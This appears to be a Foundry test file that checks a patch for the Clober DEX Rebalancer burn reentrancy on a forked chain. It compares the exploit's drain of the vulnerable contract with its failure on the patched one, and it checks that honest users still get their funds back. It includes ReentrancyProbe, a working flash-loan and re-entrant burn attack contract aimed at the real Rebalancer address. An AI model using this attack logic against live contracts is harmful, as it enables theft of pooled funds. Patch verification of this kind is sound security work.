// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {CloberDex, IRebalancer, IBookManager, IHooks, Currency, FeePolicy} from "./2024-12-CloberDEX.sol";

// Patch verification for the Clober DEX Rebalancer (Dec 2024) burn reentrancy.
//
// The fix (patch/fix.diff) is Clober's own commit 7c5b7980 (PR #31): Rebalancer._burn()
// burns the shares, settles the pool, computes the payout and writes
// pool.reserveA/B -= withdrawal BEFORE calling pool.strategy.burnHook(), and _rebalance()
// writes the settled reserves before rebalanceHook(). A burn re-entered from a hook then
// sees the up-to-date reserve.
//
// patch/runtime/<address>.hex is the patched source (patch/src/src/Rebalancer.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// The attack is the Playground's exploit contract (test/2024-12-CloberDEX.sol), which is
// the DeFiHackLabs testExploit()/onMorphoFlashLoan()/burnHook() logic of
// test/CloberDEX_exp.sol moved into a deployable contract.
//
// Run: _shared/run_poc.sh 2024-12-CloberDEX_exp --match-path test/CloberDEX_patch.sol -vv

interface IWETH {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

address constant REBALANCER = 0x6A0b87D6b74F7D5C92722F6a11714DBeDa9F3895;
IWETH constant WETH = IWETH(0x4200000000000000000000000000000000000006);
address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;

function _bookKeys(address base, address quote)
    pure
    returns (IBookManager.BookKey memory bookKeyA, IBookManager.BookKey memory bookKeyB)
{
    bookKeyA = IBookManager.BookKey({
        base: Currency.wrap(base),
        unitSize: 1,
        quote: Currency.wrap(quote),
        makerPolicy: FeePolicy.wrap(8888608),
        hooks: IHooks(address(0)),
        takerPolicy: FeePolicy.wrap(8888708)
    });
    bookKeyB = IBookManager.BookKey({
        base: Currency.wrap(quote),
        unitSize: 1,
        quote: Currency.wrap(base),
        makerPolicy: FeePolicy.wrap(8888608),
        hooks: IHooks(address(0)),
        takerPolicy: FeePolicy.wrap(8888708)
    });
}

/// Minimal ERC20 for the honest-user and probe flows.
contract MockToken {
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A strategy whose hooks do nothing (honest pool).
contract NoopStrategy {
    function mintHook(address, bytes32, uint256, uint256) external {}
    function burnHook(address, bytes32, uint256, uint256) external {}
}

/// The same flash-loan + open + mint + re-entrant burn sequence as CloberDex, but it
/// records how much WETH the two burns paid and stops after repaying Morpho (no unwrap),
/// so the patched run can be measured instead of reverting at the final unwrap.
contract ReentrancyProbe {
    MockToken public immutable fake = new MockToken();
    uint256 public rebalancerWETH;
    uint256 public paidOut;
    bool private reEntry;

    function run() external {
        rebalancerWETH = WETH.balanceOf(REBALANCER);
        IMorpho(MORPHO).flashLoan(address(WETH), rebalancerWETH * 2, "");
    }

    function onMorphoFlashLoan(uint256 amount, bytes calldata) external {
        fake.mint(address(this), amount);
        (IBookManager.BookKey memory a, IBookManager.BookKey memory b) = _bookKeys(address(WETH), address(fake));
        bytes32 key = IRebalancer(REBALANCER).open(a, b, "1", address(this));
        fake.approve(REBALANCER, type(uint256).max);
        WETH.approve(REBALANCER, amount);
        IRebalancer(REBALANCER).mint(key, amount, amount, 0);
        uint256 before = WETH.balanceOf(address(this));
        IRebalancer(REBALANCER).burn(key, rebalancerWETH, 0, 0);
        paidOut = WETH.balanceOf(address(this)) - before;
        WETH.approve(MORPHO, amount);
    }

    function burnHook(address, bytes32 key, uint256, uint256) external {
        if (!reEntry) {
            reEntry = true;
            IRebalancer(REBALANCER).burn(key, rebalancerWETH, 0, 0);
        }
    }

    function mintHook(address, bytes32, uint256, uint256) external {}
}

contract CloberDEXPatchTest is Test {
    // The fork state already holds code at this test contract's first CREATE address
    // (the original recording deployed there), so contracts are deployed with CREATE2.
    bytes32 constant SALT = keccak256("clober-patch");
    string constant PATCHED_RUNTIME = "patch/runtime/0x6a0b87d6b74f7d5c92722f6a11714dbeda9f3895.hex";

    function setUp() public {
        // Same fork block as test/CloberDEX_exp.sol.
        vm.createSelectFork("http://127.0.0.1:8548", 23_514_451 - 1);
        vm.label(REBALANCER, "Rebalancer");
        vm.label(address(WETH), "WETH");
        vm.label(MORPHO, "Morpho Blue");
    }

    function _applyPatch() internal {
        vm.etch(REBALANCER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    receive() external payable {}

    /// Control: on the original Rebalancer the exploit drains all of its WETH.
    function test_vulnerable_exploitDrainsRebalancer() public {
        uint256 vaultBefore = WETH.balanceOf(REBALANCER);
        uint256 ethBefore = address(this).balance;
        CloberDex exploit = new CloberDex{salt: SALT}();
        exploit.testExploit();
        emit log_named_decimal_uint("vulnerable: Rebalancer WETH before", vaultBefore, 18);
        emit log_named_decimal_uint("vulnerable: Rebalancer WETH after", WETH.balanceOf(REBALANCER), 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH profit", address(this).balance - ethBefore, 18);
        assertEq(WETH.balanceOf(REBALANCER), 0, "vulnerable Rebalancer is emptied");
        assertEq(address(this).balance - ethBefore, vaultBefore, "attacker takes the whole 133.71 WETH");
    }

    /// The same exploit contract and call against the patched Rebalancer: it reverts and
    /// the vault keeps every wei.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = WETH.balanceOf(REBALANCER);
        uint256 ethBefore = address(this).balance;
        CloberDex exploit = new CloberDex{salt: SALT}();
        // The two burns now return only the attacker's own deposit; after repaying the
        // flash loan it holds no WETH, so the final WETH.withdraw(133.71) reverts (empty data).
        vm.expectRevert(bytes(""));
        exploit.testExploit();
        emit log_named_decimal_uint("patched: Rebalancer WETH before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: Rebalancer WETH after", WETH.balanceOf(REBALANCER), 18);
        assertEq(WETH.balanceOf(REBALANCER), vaultBefore, "Rebalancer keeps its WETH");
        assertEq(address(this).balance, ethBefore, "attacker gains nothing");
    }

    /// Same sequence, measured: on the patched code the outer + re-entrant burn pay out
    /// exactly the 267.42 WETH the attacker deposited, not 401.12.
    function test_patched_reentrantBurnPaysOnlyTheDeposit() public {
        _applyPatch();
        uint256 vaultBefore = WETH.balanceOf(REBALANCER);
        ReentrancyProbe probe = new ReentrancyProbe{salt: SALT}();
        probe.run();
        emit log_named_decimal_uint("patched: WETH paid by both burns", probe.paidOut(), 18);
        emit log_named_decimal_uint("patched: attacker WETH after repaying Morpho", WETH.balanceOf(address(probe)), 18);
        assertEq(probe.paidOut(), 2 * vaultBefore, "burns return exactly the deposit");
        assertEq(WETH.balanceOf(address(probe)), 0, "no profit after repaying the loan");
        assertEq(WETH.balanceOf(REBALANCER), vaultBefore, "Rebalancer keeps its WETH");
    }

    /// Honest LPs: mint and burn on the patched Rebalancer still pay out pro rata.
    function test_patched_honestMintAndBurnPayProRata() public {
        _applyPatch();
        MockToken token = new MockToken{salt: SALT}();
        NoopStrategy strategy = new NoopStrategy{salt: SALT}();
        (IBookManager.BookKey memory a, IBookManager.BookKey memory b) = _bookKeys(address(WETH), address(token));
        bytes32 key = IRebalancer(REBALANCER).open(a, b, "honest", address(strategy));

        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _fund(alice, token, 10 ether);
        _fund(bob, token, 5 ether);
        uint256 vaultBefore = WETH.balanceOf(REBALANCER);

        vm.prank(alice);
        uint256 lpAlice = IRebalancer(REBALANCER).mint(key, 10 ether, 10 ether, 0);
        vm.prank(bob);
        uint256 lpBob = IRebalancer(REBALANCER).mint(key, 5 ether, 5 ether, 0);
        assertEq(lpAlice, 10 ether);
        assertEq(lpBob, 5 ether);

        vm.prank(alice);
        (uint256 aOutA, uint256 aOutB) = IRebalancer(REBALANCER).burn(key, lpAlice / 2, 0, 0);
        assertEq(aOutA, 5 ether, "alice gets half of her token back");
        assertEq(aOutB, 5 ether, "alice gets half of her WETH back");

        vm.prank(bob);
        (uint256 bOutA, uint256 bOutB) = IRebalancer(REBALANCER).burn(key, lpBob, 0, 0);
        assertEq(bOutA, 5 ether);
        assertEq(bOutB, 5 ether);

        vm.prank(alice);
        IRebalancer(REBALANCER).burn(key, lpAlice / 2, 0, 0);

        assertEq(WETH.balanceOf(alice), 10 ether, "alice got all her WETH back");
        assertEq(token.balanceOf(alice), 10 ether, "alice got all her token back");
        assertEq(WETH.balanceOf(bob), 5 ether, "bob got all his WETH back");
        assertEq(WETH.balanceOf(REBALANCER), vaultBefore, "other pools' WETH untouched");
    }

    function _fund(address user, MockToken token, uint256 amount) internal {
        vm.deal(user, amount);
        vm.startPrank(user);
        WETH.deposit{value: amount}();
        WETH.approve(REBALANCER, amount);
        token.approve(REBALANCER, amount);
        vm.stopPrank();
        token.mint(user, amount);
    }
}
